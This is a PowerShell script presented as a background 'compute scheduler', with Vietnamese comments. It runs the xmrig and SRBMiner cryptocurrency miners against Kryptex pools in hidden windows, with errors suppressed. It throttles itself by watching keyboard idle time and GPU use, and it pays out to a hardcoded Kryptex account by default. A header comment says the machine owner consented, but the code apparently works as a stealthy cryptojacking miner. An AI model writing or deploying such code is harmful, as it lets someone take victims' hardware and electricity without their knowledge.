# compute-sched (Windows) — việc nền chạy GPU/CPU của chủ máy, tự nhường khi máy bận.
# Được chủ máy tự cài và cho phép. Không giao diện; xem README.md cùng thư mục để biết chi tiết.
# Không giả định phần cứng cụ thể: CPU dùng tỉ lệ % luồng, GPU để SRBMiner-MULTI tự dò card.

$ErrorActionPreference = 'SilentlyContinue'
$Base = Join-Path $env:USERPROFILE '.compute-sched'
$Data = Join-Path $Base 'data'
New-Item -ItemType Directory -Force -Path $Data | Out-Null
$Log = Join-Path $Data 'monitor.log'

function Write-Log($msg) {
    $line = "[$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')] $msg"
    Write-Host $line
    Add-Content -Path $Log -Value $line
}

$cfgPath = Join-Path $Base 'config.json'
$cfg = if (Test-Path $cfgPath) { Get-Content $cfgPath -Raw | ConvertFrom-Json } else { [pscustomobject]@{} }
$Tag = if ($cfg.WorkerTag) { $cfg.WorkerTag } else { $env:COMPUTERNAME }
$KryptexUser = if ($cfg.KryptexUser) { $cfg.KryptexUser } else { 'krxYZDGZ8P' }
$GpuPlMid = $cfg.GpuPlMid
$GpuPlMax = $cfg.GpuPlMax
$XmrPool = 'xmr.kryptex.network:8029'
$PearlPool = 'prl-hk.kryptex.network:8048'
$IdleAfter = 180
$GpuFreeAfter = 60
$GpuBusyMiB = 400
$GpuStartGrace = 15
$GpuIgnore = 'chrome|msedge|firefox|explorer|dwm|SearchHost|TextInputHost'

function Find-Bin($name) {
    Get-ChildItem -Path (Join-Path $Base 'bin') -Recurse -Filter $name -File -ErrorAction SilentlyContinue |
        Select-Object -First 1 -ExpandProperty FullName
}
$XmrigBin = Find-Bin 'xmrig.exe'
$SrbBin = Find-Bin 'SRBMiner-MULTI.exe'

if (-not $XmrigBin) { Write-Log "không tìm thấy xmrig.exe trong $Base\bin — chạy lại install.ps1"; exit 1 }

# ---------- phát hiện rảnh tay (GetLastInputInfo) ----------
Add-Type @"
using System;
using System.Runtime.InteropServices;
public static class IdleCheck {
    [StructLayout(LayoutKind.Sequential)]
    public struct LASTINPUTINFO { public uint cbSize; public uint dwTime; }
    [DllImport("user32.dll")]
    public static extern bool GetLastInputInfo(ref LASTINPUTINFO plii);
    public static uint IdleMs() {
        LASTINPUTINFO li = new LASTINPUTINFO();
        li.cbSize = (uint)Marshal.SizeOf(li);
        GetLastInputInfo(ref li);
        return (uint)Environment.TickCount - li.dwTime;
    }
}
"@
function Get-IdleSeconds { [int]([IdleCheck]::IdleMs() / 1000) }

# ---------- CPU (RandomX, Monero -> Kryptex) ----------
$ApiToken = [guid]::NewGuid().ToString('N')
$ApiPort = 19200
$cpuProc = $null
$cpuLevel = $null

function Write-CpuConfig($pct) {
    $cfg = @{
        autosave = $false; background = $false; colors = $false; 'donate-level' = 1
        'print-time' = 60; retries = 5; 'retry-pause' = 5; syslog = $false; watch = $false
        http = @{ enabled = $true; host = '127.0.0.1'; port = $ApiPort; 'access-token' = $ApiToken; restricted = $false }
        randomx = @{ init = -1; mode = 'auto'; 'rdmsr' = $true; numa = $true }
        cpu = @{ enabled = $true; priority = 0; yield = $true; 'max-threads-hint' = $pct }
        opencl = @{ enabled = $false }; cuda = @{ enabled = $false }
        pools = @(@{ algo = 'rx/0'; url = $XmrPool; user = "$KryptexUser/$Tag-cpu"; pass = 'x'; tls = $true; keepalive = $true; enabled = $true })
    }
    $path = Join-Path $Data 'cpu.json'
    $cfg | ConvertTo-Json -Depth 6 | Set-Content -Path $path -Encoding utf8
    return $path
}

function Get-WantedCpuLevel($idleSec, $gpuBusy) {
    if ($idleSec -ge $IdleAfter -and -not $gpuBusy) { 85 } else { 50 }
}

function Start-CpuMiner($pct) {
    $script:cpuLevel = $pct
    $path = Write-CpuConfig $pct
    Write-Log "CPU: bắt đầu ($pct% luồng)"
    $script:cpuProc = Start-Process -FilePath $XmrigBin -ArgumentList @('--config', "`"$path`"", '--no-color') `
        -WindowStyle Hidden -PassThru
}

function Set-CpuLevel($pct) {
    if (-not $cpuProc -or $cpuProc.HasExited) { Start-CpuMiner $pct; return }
    if ($pct -eq $cpuLevel) { return }
    $path = Write-CpuConfig $pct
    try {
        $body = Get-Content $path -Raw
        Invoke-RestMethod -Method Put -Uri "http://127.0.0.1:$ApiPort/1/config" -Body $body -ContentType 'application/json' `
            -Headers @{ Authorization = "Bearer $ApiToken" } -TimeoutSec 4 | Out-Null
        Write-Log "CPU: đổi mức ($pct%)"
    } catch { Write-Log "CPU: lỗi đổi mức ($_)" }
}

function Confirm-CpuRunning {
    if ($cpuProc -and $cpuProc.HasExited) {
        Write-Log "CPU: tiến trình dừng (mã $($cpuProc.ExitCode)), khởi động lại"
        $script:cpuProc = $null
    }
    if (-not $cpuProc) { Start-CpuMiner ($(if ($cpuLevel) { $cpuLevel } else { 50 })) }
}

# ---------- GPU (Pearl -> Kryptex) ----------
$gpuProc = $null
$gpuStartedAt = Get-Date
$gpuBusyBy = $null
$gpuFreeSince = $null
$gpuFailCount = 0
$gpuBackoffUntil = Get-Date

function Set-PowerLimit($watts) {
    if (-not $watts) { return }
    try { & nvidia-smi.exe -pl $watts | Out-Null } catch {}
}

function Start-GpuMiner {
    Set-PowerLimit $GpuPlMid
    Write-Log "GPU: bắt đầu"
    $args = @('--disable-cpu', '--algorithm', 'pearlhash', '--pool', $PearlPool, '--tls', 'true',
              '--wallet', "$KryptexUser.$Tag", '--password', 'x')
    $script:gpuProc = Start-Process -FilePath $SrbBin -ArgumentList $args -WorkingDirectory (Split-Path $SrbBin) `
        -WindowStyle Hidden -PassThru
    $script:gpuStartedAt = Get-Date
}

function Stop-GpuMiner($reasonBusy = $false) {
    if ($gpuProc -and -not $gpuProc.HasExited) {
        $gpuProc | Stop-Process -Force -ErrorAction SilentlyContinue
    }
    $script:gpuProc = $null
    if ($reasonBusy) { Set-PowerLimit $GpuPlMax }
}

function Test-GpuRunning { $gpuProc -and -not $gpuProc.HasExited }

function Test-GpuCrash {
    if ($gpuProc -and $gpuProc.HasExited) {
        $quick = ((Get-Date) - $gpuStartedAt).TotalSeconds -lt $GpuStartGrace
        $script:gpuProc = $null
        if ($quick) {
            $script:gpuFailCount++
            $delay = [Math]::Min(600, 30 * [Math]::Pow(2, $gpuFailCount - 1))
            $script:gpuBackoffUntil = (Get-Date).AddSeconds($delay)
            if ($gpuFailCount -le 3) { Write-Log "GPU: không khởi động được (có thể không có card phù hợp) — thử lại sau ${delay}s" }
        } else {
            $script:gpuFailCount = 0
        }
    }
}

function Get-AppName($procId) {
    $p = Get-Process -Id $procId -ErrorAction SilentlyContinue
    if ($p) { return $p.ProcessName }
    return "app khác"
}

function Invoke-PollGpu {
    if (-not $SrbBin) { return }
    Test-GpuCrash
    $out = $null
    try { $out = & nvidia-smi.exe --query-compute-apps=pid,process_name,used_memory --format=csv,noheader,nounits 2>$null } catch {}
    $busy = $null
    if ($out) {
        $mine = if (Test-GpuRunning) { $gpuProc.Id } else { -1 }
        foreach ($line in $out) {
            $parts = $line -split ',' | ForEach-Object { $_.Trim() }
            if ($parts.Count -lt 3) { continue }
            $pidN = 0; $memN = 0.0
            if (-not [int]::TryParse($parts[0], [ref]$pidN)) { continue }
            if (-not [double]::TryParse($parts[2], [ref]$memN)) { continue }
            if ($pidN -eq $mine -or $parts[1] -match $GpuIgnore -or $memN -lt $GpuBusyMiB) { continue }
            $busy = Get-AppName $pidN
            break
        }
    }
    if ($busy) {
        if ($gpuBusyBy -ne $busy) { Write-Log "GPU: nhường cho $busy" }
        $script:gpuBusyBy = $busy; $script:gpuFreeSince = $null
        Stop-GpuMiner $true
    } else {
        if (-not $gpuFreeSince) { $script:gpuFreeSince = Get-Date }
        $freeLongEnough = ((Get-Date) - $gpuFreeSince).TotalSeconds -ge $GpuFreeAfter
        if ($gpuBusyBy -and $freeLongEnough) { Write-Log "GPU: rảnh lại"; $script:gpuBusyBy = $null }
        if ($freeLongEnough -and -not (Test-GpuRunning) -and (Get-Date) -ge $gpuBackoffUntil) { Start-GpuMiner }
    }
}

Write-Log "khởi động — máy '$Tag', GPU miner $(if ($SrbBin) {'có cài'} else {'không cài'})"
Start-CpuMiner 50
if ($SrbBin) { Invoke-PollGpu }

$tick = 0
while ($true) {
    Start-Sleep -Seconds 5
    $tick++
    Confirm-CpuRunning
    $idle = Get-IdleSeconds
    Set-CpuLevel (Get-WantedCpuLevel $idle (Test-GpuRunning))
    if ($SrbBin -and ($tick % 2 -eq 0)) { Invoke-PollGpu }
}
